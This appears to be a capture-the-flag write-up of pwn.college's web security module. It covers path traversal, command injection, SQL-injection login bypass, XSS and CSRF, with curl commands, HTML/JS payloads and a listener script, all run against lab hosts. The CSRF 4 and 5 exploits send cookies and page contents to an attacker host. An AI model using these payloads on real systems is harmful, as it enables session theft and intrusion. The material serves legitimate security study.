# Web Security

> 🌐 **Web version:** [imagitech.online/writeups/pwn-college/intro-to-cybersecurity/web-security](https://imagitech.online/writeups/pwn-college/intro-to-cybersecurity/web-security)

> Module 1 of 7 in [Intro to Cybersecurity](https://pwn.college/intro-to-cybersecurity/) on pwn.college, covering content injection, XSS, and CSRF. Solved on the path to attaining the 🥋 **Orange Belt**.

---

## Overview

This module walks through the fundamentals of client-side web vulnerabilities:

| Topic                                 | What it tests                                                                 |
| ------------------------------------- | ----------------------------------------------------------------------------- |
| **Content Injection**                 | Injecting unsanitised user input into HTML responses                          |
| **Path Traversal**                    | Accessing files outside applications outside of application's intended folder |
| **Command Injection**                 | Injecting commands into the shell via web inputs                              |
| **Authentication Bypass**             | Bypassing authentication logic of an application                              |
| **SQL Injection**                     | Exploiting unsanitised SQL queries                                            |
| **Cross-Site Scripting (XSS)**        | Executing attacker-controlled JavaScript in a victim's browser                |
| **Cross-Site Request Forgery (CSRF)** | Forging authenticated requests from a victim's session                        |

---

## Path Traversal

Accessing files outside the web server's intended root directory using `../` sequences. Using `--path-as-is` prevents `curl` from collapsing dot-segments locally before sending the HTTP request:

```bash
# Direct traversal out of /repository
curl -v --path-as-is "http://challenge.localhost/repository/../../flag"

# Traversing out of nested static path /serve/fortunes
curl -v --path-as-is "http://challenge.localhost/serve/fortunes/../../../flag"
```

---

## Command Injection

Injecting shell metacharacters (`;` or URL-encoded newline `%0A`) into parameters passed unsanitized to a system shell:

```bash
# Semicolon command separator
curl -v "http://challenge.localhost/task?file-or-directory=hello+%3B+ls"

# Newline injection (%0A) after expected wildcard argument
curl "http://challenge.localhost/task?filepath=*+%0A+cat+/flag"
```

---

## Authentication Bypass & SQL Injection

Injecting SQL comment sequences (`"--` or `'--`) into login form parameters so the trailing password check is commented out:

```bash
curl -i "http://challenge.localhost/" \
  -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-raw 'username=admin"--&password=password'
```

*(Also tested with single-quote termination `username=admin'--&password=password` depending on backend query quoting.)*

---

## Cross-Site Scripting (XSS)

XSS allows an attacker to inject and execute JavaScript in the context of a target website inside another user's browser.

## Stored XSS

The payload is persisted server-side (DB, log, comment field) and served to every subsequent visitor.

### XSS 1

Injecting an `<input>` textbox

```html
<input>pwned</input>
```

### XSS 2

Triggering an alert saying PWNED

```html
</textarea><script>alert("PWNED")</script>
```

## Reflected XSS

The payload travels in the request (URL param, form field) and is immediately echoed back in the response.

### XSS 3

Specifically-crafted URL with the right URL parameters

```bash
hacker@web-security~xss-3:/challenge$ ./victim
http://challenge.localhost/?msg=%3C%2Ftextarea%3E%3Cscript%3Ealert%28%22PWNED%22%29%3C%2Fscript%3E
Problem reading geckodriver versions: error sending request for url
(https://raw.githubusercontent.com/SeleniumHQ/selenium/trunk/common/geckodriver/geckodriver-support.json).
Using latest geckodriver version Exception managing firefox: error sending
request for url (https://github.com/mozilla/geckodriver/releases/latest) Error
sending stats to Plausible: error sending request for url
(https://plausible.io/api/event) Visiting
http://challenge.localhost/?msg=%3C%2Ftextarea%3E%3Cscript%3Ealert%28%22PWNED%22%29%3C%2Fscript%3E
Alert triggered! Your reward: pwn.college{...}
```

### XSS 4

Bust out of context and alert("PWNED")

```bash
hacker@web-security~xss-4:/challenge$ ./victim http://challenge.localhost/?msg=%3C%2Ftextarea%3E%3Cscript%3Ealert%28%22PWNED%22%29%3C%2Fscript%3E
Problem reading geckodriver versions: error sending request for url (https://raw.githubusercontent.com/SeleniumHQ/selenium/trunk/common/geckodriver/geckodriver-support.json). Using latest geckodriver version
Exception managing firefox: error sending request for url (https://github.com/mozilla/geckodriver/releases/latest)
Error sending stats to Plausible: error sending request for url (https://plausible.io/api/event)
Visiting http://challenge.localhost/?msg=%3C%2Ftextarea%3E%3Cscript%3Ealert%28%22PWNED%22%29%3C%2Fscript%3E
Alert triggered! Your reward:
pwn.college{...}
```

**Challenge approach:**

1. Find a parameter reflected in the page source.
2. Determine the injection context (HTML body / attribute / script block).
3. Craft a payload that breaks out of the current context.
4. Escalate, exfiltrate cookies with `document.cookie` or probe session tokens.

### DOM XSS

The vulnerability lives entirely in client-side JavaScript; the server never sees the payload.

```javascript
// Vulnerable sink example
document.getElementById('output').innerHTML = location.hash.slice(1);

// Payload in the URL fragment, never sent to server
https://victim.com/page#<img src=x onerror=alert(1)>
```

---

## Cross-Site Request Forgery (CSRF)

CSRF abuses the fact that browsers automatically attach cookies to any request matching the cookie's domain/path, regardless of _which_ site initiated the request.

### CSRF 1 - Publish Flag Post of Admin with CSRF

This dojo is blog where users can write posts to publish (`/publish`) or save to drafts (`/draft`). The challenge wants us to publish the flag which is in the admin's draft.
We would do this by setting up a python server on our machine to host our payload in a .html file and the victim (admin) visits our URL which executes `/publish` to publish the victims drafts, thereby revealing the post containing the flag on the general blog.

#### Exploit Skeleton

`index.html` - hosted on our server `http://hacker.localhost:1337/`

```html
<html>
  <body>
    <form action="http://challenge.localhost/publish" method="get">
      Post:<textarea name="content">Tis I admin</textarea>
      <input type="checkbox" name="publish" value="on" checked />Publish
      <input type="submit" value="Save" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

```bash
hacker@web-security~csrf-1:~$ python3 -m http.server 1337
Serving HTTP on 0.0.0.0 port 1337 (http://0.0.0.0:1337/) ...
```

Then deploy to the victim

```bash
hacker@web-security~csrf-1:/challenge$ ./victim http://hacker.localhost:1337/index.html
Problem reading geckodriver versions: error sending request for url (https://raw.githubusercontent.com/SeleniumHQ/selenium/trunk/common/geckodriver/geckodriver-support.json). Using latest geckodriver version
Exception managing firefox: error sending request for url (https://github.com/mozilla/geckodriver/releases/latest)
Error sending stats to Plausible: error sending request for url (https://plausible.io/api/event)
Visiting http://challenge.localhost:80/
Logging in as admin...
Logged in!
Visiting the attacker's website (http://hacker.localhost:1337/)...
Visited! Go check if the attack worked!
```

Then at my end, it shows it was visited

```bash
hacker@web-security~csrf-1:~$ python3 -m http.server 1337
Serving HTTP on 0.0.0.0 port 1337 (http://0.0.0.0:1337/) ...
127.0.0.1 - - [05/Nov/2026 15:22:19] "GET / HTTP/1.1" 200 -
```

Then I go back to the blog and find out the admins drafts have been published

```text
Author: admin
pwn.college{...}
```

> [!TIP]
> **HTML naming**
> - `index.html`: use the default instead of something like `exploit.html`, else
>   it won't work and you'd go down the rabbit whole of why.

### CSRF 2 - POST

#### Exploit Skeleton

```html
<html>
  <body>
    <form action="http://challenge.localhost/publish" method="post">
      Post:<textarea name="content">Tis I admin</textarea>
      <input type="checkbox" name="publish" value="on" checked />Publish
      <input type="submit" value="Save" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### CSRF 3 - Trigger a XSS to Invoke `alert(PWNED)`

#### Exploit Skeleton

```html
<html>
  <body>
    <form action="http://challenge.localhost/ephemeral" method="get">
      <input
        type="hidden"
        name="msg"
        value='</textarea><script>alert("PWNED")</script></textarea>'
      />
      <input type="checkbox" name="publish" value="on" checked />Publish
      <input type="submit" value="Save" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### CSRF 4 - Leading to a XSS Leading to a Cookie Leak

#### Exploit Skeleton

```html
<html>
  <body>
    <form action="http://challenge.localhost/ephemeral" method="get">
      <input
        type="hidden"
        name="msg"
        value='</textarea><script>new Image().src="http://hacker.localhost:1337/?c="+encodeURIComponent(document.cookie)</script></textarea>'
      />
      <input type="checkbox" name="publish" value="on" checked />Publish
      <input type="submit" value="Save" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### CSRF 5 - Read the Page with the Flag using Javascript's `fetch()`

#### Exploit Skeleton

```html
<html>
  <body>
    <form action="http://challenge.localhost/ephemeral" method="get">
      <input
        type="hidden"
        name="msg"
        value='</textarea><script>fetch("http://challenge.localhost/").then(r=>r.text()).then(h=>fetch("http://hacker.localhost:1337/",{method:"POST",body:h}))</script></textarea>'
      />
      <input type="checkbox" name="publish" value="on" checked />Publish
      <input type="submit" value="Save" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

I had Deepseek build me a listener

`server.py`

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/index.html"):
            with open("index.html", "rb") as f:
                body = f.read()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length)
        print("=== POST BODY ===")
        print(body.decode("utf-8", "replace"))
        self.send_response(200)
        self.end_headers()

HTTPServer(("0.0.0.0", 1337), Handler).serve_forever()
```

Deploy to victim

```bash
hacker@web-security~csrf-5:/challenge$ ./victim http://hacker.localhost:1337/index.html
Problem reading geckodriver versions: error sending request for url (https://raw.githubusercontent.com/SeleniumHQ/selenium/trunk/common/geckodriver/geckodriver-support.json). Using latest geckodriver version
Exception managing firefox: error sending request for url (https://github.com/mozilla/geckodriver/releases/latest)
Error sending stats to Plausible: error sending request for url (https://plausible.io/api/event)
Visiting http://challenge.localhost:80/
Logging in as admin...
Logged in!
Visiting the attacker's website (http://hacker.localhost:1337/)...
Visited! Go check if the attack worked!
```

Then on my server, I receive the contents of the page

```bash
hacker@web-security~csrf-5:~$ python3 server.py
127.0.0.1 - - [05/Nov/2026 15:50:08] "GET / HTTP/1.1" 200 -
=== POST BODY ===
<html><body>
Welcome to pwnpost, now with users!<hr>

            <form action=draft method=post>
              Post:<textarea name=content>Write something!</textarea>
              <input type=checkbox name=publish>Publish
              <input type=submit value=Save>
            </form><br>
            <form action=publish method=post><input type=submit value="Publish All Drafts"></form><hr>
        <h2>Author: admin</h2><b>YOUR POST:</b> pwn.college{...}<hr>
</body></html>
127.0.0.1 - - [05/Nov/2026 15:50:08] "POST / HTTP/1.1" 200
```

### CSRF Defences (and bypasses tested in the module)

| Defence                                             | Bypass                                                          |
| --------------------------------------------------- | --------------------------------------------------------------- |
| **CSRF token** (correctly implemented)              | No bypass, must leak the token first (via XSS, CORS, referrer) |
| **SameSite=Lax** cookie                             | Still vulnerable to top-level navigation (`GET`) requests       |
| **Origin / Referer check**                          | Spoof with null origin, or chain via open redirect              |
| **Custom request header** (e.g. `X-Requested-With`) | Only effective if CORS blocks the preflight                     |
